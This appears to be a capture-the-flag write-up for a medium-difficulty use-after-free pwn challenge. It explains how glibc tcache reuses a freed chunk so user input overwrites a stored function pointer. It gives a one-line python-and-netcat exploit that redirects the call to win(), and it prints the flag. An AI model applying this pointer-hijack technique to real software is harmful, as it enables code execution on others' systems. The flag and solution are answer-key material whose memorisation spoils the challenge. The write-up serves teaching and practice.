# Use After Free

**Category:** Pwn  
**Points:** 200  
**Difficulty:** medium  
**Date solved:** 2026-12-07  
**Connection:** nc chals.tropicalhunters.com 9003  

## Challenge statement

An object stores a pointer to its delivery function. The program frees it and allocates another object of the same size. Overwrite that reused object and make the call jump to the winning function.

## Status

Solved. Full technical write-up below.

## Analysis

A `0x28`-byte object holds a function pointer at offset `+0x20` (pointing to
`normal_delivery`). It is freed with `free()`, and a second object of the same size is
then allocated, which glibc's tcache allocator reuses at the exact same address as the
freed chunk. The program reads up to `0x28` user-controlled bytes into that second
object, then calls the function pointer that still lives at `+0x20` of the first
pointer (pointing to the same memory).

## Exploitation

`0x20` bytes of padding followed by the address of `win()` (`0x401291`, which prints
the flag and exits) in little-endian:

```bash
python3 -c "import struct,sys; sys.stdout.buffer.write(b'A'*0x20 + struct.pack('<Q', 0x401291))" | nc chals.tropicalhunters.com 9003
```

## Flag

```
TH{6ecqllFn2b105wWhVh5jmxq2}
```
